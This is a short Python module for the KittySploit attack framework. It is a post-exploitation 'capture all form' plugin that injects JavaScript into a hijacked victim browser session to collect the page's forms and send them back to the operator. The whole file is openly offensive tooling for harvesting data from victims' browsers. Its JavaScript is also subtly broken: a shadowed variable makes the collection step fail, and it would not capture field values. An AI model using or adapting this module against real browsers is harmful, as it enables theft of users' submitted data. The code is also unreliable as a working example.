from kittysploit import *
from lib.post.browser.session import BrowserSessionMixin

class Module(Post, BrowserSessionMixin):

    __info__ = {
        "name": "capture all form",
        "description": "Capture all form data from the browser victim",
        "author": "KittySploit Team",
        "browser": Browser.ALL,
        "platform": Platform.ALL,
        "tags": ["browser", "gather", "post"],
        "session_type": SessionType.BROWSER,
    }

    def check(self):
        return self.browser_check()

    def run(self):

        code_js = """
        (function() {
            const forms = document.querySelectorAll('form');
            const formData = [];
            forms.forEach(form => {
                const formData = {
                    action: form.action,
                    method: form.method,
                    elements: form.elements
                };
                formData.push(formData);
            });
            return JSON.stringify(formData, null, 2);
        })();
        """
        return self.send_js(code_js)